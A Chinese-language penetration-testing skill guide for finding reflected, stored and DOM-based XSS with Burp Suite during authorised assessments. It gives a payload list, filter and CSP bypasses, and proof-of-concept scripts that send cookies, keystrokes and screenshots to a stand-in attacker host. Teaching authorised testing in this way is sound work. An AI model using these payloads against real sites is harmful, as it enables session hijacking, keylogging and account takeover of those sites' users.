---
name: testing-for-xss-vulnerabilities-with-burpsuite
description: 在授权的安全评估过程中，使用 Burp Suite 的扫描器、Intruder 和 Repeater 工具识别和验证跨站脚本（XSS）漏洞。
domain: cybersecurity
subdomain: web-application-security
tags: [penetration-testing, xss, burpsuite, owasp, web-security, cross-site-scripting]
version: "1.0"
author: mahipal
license: Apache-2.0
---

# 使用 Burp Suite 测试 XSS 漏洞

## 适用场景

- 在授权的 Web 应用渗透测试中查找反射型（Reflected）、存储型（Stored）和 DOM 型 XSS 时
- 验证自动化漏洞扫描器报告的 XSS 发现时
- 测试内容安全策略（CSP，Content Security Policy）和 XSS 过滤器的有效性时
- 评估单页应用程序（SPA，Single-Page Application）的客户端安全时
- 在针对 XSS 漏洞的漏洞赏金计划中

## 前置条件

- **授权**：目标应用程序的书面测试范围和交战规则
- **Burp Suite Professional**：具有主动扫描能力的授权版本
- **浏览器**：已安装 Burp CA 证书的 Firefox 或 Chromium
- **FoxyProxy**：已配置将流量路由到 Burp 代理（127.0.0.1:8080）的浏览器扩展
- **目标应用程序**：具有有效测试凭据的已认证访问
- **XSS Payload 列表**：自定义词表或 Burp 内置 XSS Payload 集

## 工作流程

### 步骤 1：配置 Burp Suite 并映射应用程序

设置代理并爬取应用程序，发现所有输入向量。

```
# Burp Suite 配置
1. Proxy > Options > Proxy Listeners: 127.0.0.1:8080
2. Target > Scope: 添加目标域名（例如 *.target.example.com）
3. Dashboard > New Scan > Crawl only > 选择目标 URL
4. 在 Dashboard 设置中启用"Passive scanning"

# 浏览器设置
- 安装 Burp CA: http://burpsuite → CA Certificate
- 将证书导入浏览器信任存储
- 配置代理: 127.0.0.1:8080
- 手动浏览应用程序以构建站点地图
```

### 步骤 2：使用 Burp Repeater 识别反射点

将请求发送到 Repeater 并注入唯一的金丝雀字符串，找出用户输入被反射的位置。

```
# 在 Burp Repeater 中，向每个参数注入唯一的金丝雀字符串:
GET /search?q=xsscanary12345 HTTP/1.1
Host: target.example.com

# 检查响应中金丝雀字符串的反射:
# 在响应正文中搜索 "xsscanary12345"
# 记录上下文: HTML body、属性、JavaScript、URL 等

# 测试多种注入上下文:
# HTML body: <p>Results for: xsscanary12345</p>
# 属性: <input value="xsscanary12345">
# JavaScript: var search = "xsscanary12345";
# URL 上下文: <a href="/page?q=xsscanary12345">

# 测试 HTML 特殊字符以检查编码处理:
GET /search?q=xss<>"'&/ HTTP/1.1
Host: target.example.com
# 检查哪些字符被未编码地反射
```

### 步骤 3：使用上下文特定的 Payload 测试反射型 XSS

根据反射上下文，构造有针对性的 XSS Payload。

```
# HTML Body 上下文 - 基本 Payload
GET /search?q=<script>alert(document.domain)</script> HTTP/1.1
Host: target.example.com

# HTML 属性上下文 - 逃脱属性
GET /search?q=" onfocus=alert(document.domain) autofocus=" HTTP/1.1
Host: target.example.com

# JavaScript 字符串上下文 - 逃脱字符串
GET /search?q=';alert(document.domain)// HTTP/1.1
Host: target.example.com

# 事件处理器上下文 - 使用替代事件
GET /search?q=<img src=x onerror=alert(document.domain)> HTTP/1.1
Host: target.example.com

# SVG 上下文
GET /search?q=<svg onload=alert(document.domain)> HTTP/1.1
Host: target.example.com

# 如果尖括号被过滤，尝试编码:
GET /search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
Host: target.example.com
```

### 步骤 4：使用 Burp Intruder 测试存储型 XSS

使用 Burp Intruder 对评论、个人资料和消息等输入字段测试存储型 XSS。

```
# Burp Intruder 配置:
# 1. 右键点击请求 > Send to Intruder
# 2. Positions 选项卡: 标记可注入参数
# 3. Payloads 选项卡: 加载 XSS Payload 列表

# Intruder 的示例 Payload 列表:
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">
"><img src=x onerror=alert(1)>
'-alert(1)-'
\'-alert(1)//

# 在 Intruder > Options > Grep - Match 中:
# 添加匹配模式: "alert(1)"、"onerror="、"<script>"
# 这会标记 Payload 被反射/存储的响应
```

### 步骤 5：测试 DOM 型 XSS

使用 Burp 的 DOM Invader 识别不安全处理用户输入的客户端 JavaScript。

```
# 在 Burp 内置浏览器中启用 DOM Invader:
# 1. 打开 Burp 内置的 Chromium 浏览器
# 2. 点击 DOM Invader 扩展图标 > 启用
# 3. 设置金丝雀值（例如 "domxss"）

# 需要监控的常见 DOM XSS 接收点（Sink）:
# - document.write()
# - innerHTML
# - outerHTML
# - eval()
# - setTimeout() / setInterval() 使用字符串参数
# - location.href / location.assign()
# - jQuery .html() / .append()

# 常见 DOM XSS 来源（Source）:
# - location.hash
# - location.search
# - document.referrer
# - window.name
# - postMessage 数据

# 测试基于 URL fragment 的 DOM XSS:
https://target.example.com/page#<img src=x onerror=alert(1)>

# 通过 document.referrer 测试:
# 创建一个链接到目标的页面，referrer 中包含 XSS
```

### 步骤 6：绕过 XSS 过滤器和 CSP

当基本 Payload 被拦截时，使用高级技术绕过防护措施。

```
# CSP 分析 - 检查响应头:
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com

# 常见 CSP 绕过:
# 如果允许 'unsafe-inline':
<script>alert(document.domain)</script>

# 如果某个 CDN 被加入白名单（例如 cdnjs.cloudflare.com）:
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>

# 过滤器绕过技术:
# 大小写变化: <ScRiPt>alert(1)</ScRiPt>
# 空字节: <scr%00ipt>alert(1)</script>
# 双重编码: %253Cscript%253Ealert(1)%253C/script%253E
# HTML 实体: <img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
# Unicode 转义: <script>\u0061lert(1)</script>

# 在 Burp Suite > BApp Store 中安装 "Hackvertor"
# 使用 Hackvertor 标签对 Payload 进行编码:
# <@hex_entities>alert(document.domain)<@/hex_entities>
```

### 步骤 7：验证影响并记录发现

确认可利用性并记录完整的攻击链。

```
# 演示真实影响的概念验证 Payload:
# Cookie 窃取:
<script>
fetch('https://attacker-server.example.com/steal?c='+document.cookie)
</script>

# 通过 XSS 进行会话劫持:
<script>
new Image().src='https://attacker-server.example.com/log?cookie='+document.cookie;
</script>

# 键盘记录器 Payload（演示影响严重性）:
<script>
document.onkeypress=function(e){
  fetch('https://attacker-server.example.com/keys?k='+e.key);
}
</script>

# 使用 html2canvas 截图（存储型 XSS 影响）:
<script src="https://html2canvas.hertzen.com/dist/html2canvas.min.js"></script>
<script>
html2canvas(document.body).then(function(canvas){
  fetch('https://attacker-server.example.com/screen',{
    method:'POST',body:canvas.toDataURL()
  });
});
</script>

# 记录每个发现时需包含:
# - URL 和参数
# - 使用的 Payload
# - 告警/执行的截图
# - 影响评估
# - 复现步骤
```

## 核心概念

| 概念 | 描述 |
|------|------|
| **反射型 XSS** | Payload 从当前 HTTP 请求立即包含在服务器响应中 |
| **存储型 XSS** | Payload 持久化存储在服务器（数据库、文件）并呈现给其他用户 |
| **DOM 型 XSS** | Payload 完全由 JavaScript 在客户端处理，无服务器反射 |
| **XSS 接收点（Sink）** | 执行或渲染不可信输入的 JavaScript 函数或 DOM 属性 |
| **XSS 来源（Source）** | 攻击者控制的数据进入客户端应用程序的位置 |
| **CSP** | 限制页面上可执行脚本的内容安全策略（Content Security Policy）头 |
| **上下文感知编码** | 根据输出上下文应用正确的编码（HTML、JS、URL、CSS） |
| **变异 XSS（mXSS）** | 利用 DOM 序列化过程中浏览器 HTML 解析器不一致性的 XSS |

## 工具与系统

| 工具 | 用途 |
|------|------|
| **Burp Suite Professional** | 主要测试平台，包含扫描器、Intruder、Repeater 和 DOM Invader |
| **DOM Invader** | Burp 内置的浏览器扩展，用于 DOM XSS 测试 |
| **Hackvertor** | 用于高级 Payload 编码和转换的 Burp BApp |
| **XSS Hunter** | 盲 XSS 检测平台，捕获执行证据 |
| **Dalfox** | 带参数分析的 CLI XSS 扫描工具（`go install github.com/hahwul/dalfox/v2@latest`） |
| **CSP Evaluator** | Google 提供的内容安全策略有效性分析工具 |

## 常见场景

### 场景 1：搜索功能中的反射型 XSS
搜索页面在结果标题中未经编码地反射查询参数。在搜索参数中注入 `<script>alert(document.domain)</script>`，并通过反射型 XSS 演示 Cookie 窃取。

### 场景 2：评论系统中的存储型 XSS
博客评论表单对 `<script>` 标签进行了过滤，但允许 `<img>` 标签。使用 `<img src=x onerror=alert(document.domain)>` 实现存储型 XSS，对每个加载该页面的访问者触发。

### 场景 3：SPA 中的 DOM 型 XSS
一个 React/Angular SPA 读取 `window.location.hash` 并通过 `innerHTML` 将其注入 DOM。使用 DOM Invader 追踪来源到接收点的数据流，并在 URL fragment 中构造 Payload。

### 场景 4：带严格 CSP 的 WAF 后的 XSS
WAF 阻断了常见 XSS 模式，CSP 限制了内联脚本。发现白名单域上的 JSONP 端点，并将其用作脚本 Gadget 来绕过 CSP。

## 输出格式

```
## XSS 漏洞发现

**漏洞类型**: 存储型跨站脚本（XSS）
**严重级别**: 高危（CVSS 8.1）
**位置**: POST /api/comments → `body` 参数
**类型**: 存储型 XSS
**OWASP 类别**: A03:2021 - 注入

### 复现步骤
1. 访问 https://target.example.com/blog/post/123
2. 提交评论，正文为: <img src=x onerror=alert(document.domain)>
3. 重新加载页面；Payload 在浏览器中执行

### 影响
- 通过 Cookie 窃取对所有查看该页面用户进行会话劫持
- 通过会话令牌外泄实现账户接管
- 博客文章页面被篡改
- 通过注入的登录表单进行钓鱼攻击

### CSP 状态
- 不存在 Content-Security-Policy 头
- 未设置 X-XSS-Protection 头

### 修复建议
1. 实施上下文感知的输出编码（HTML 上下文使用 HTML 实体编码）
2. 部署带严格 nonce 脚本白名单的内容安全策略
3. 对用户生成的 HTML 内容使用 DOMPurify 库进行清洗
4. 在会话 Cookie 上设置 HttpOnly 和 Secure 标志
5. 添加 X-Content-Type-Options: nosniff 响应头
```
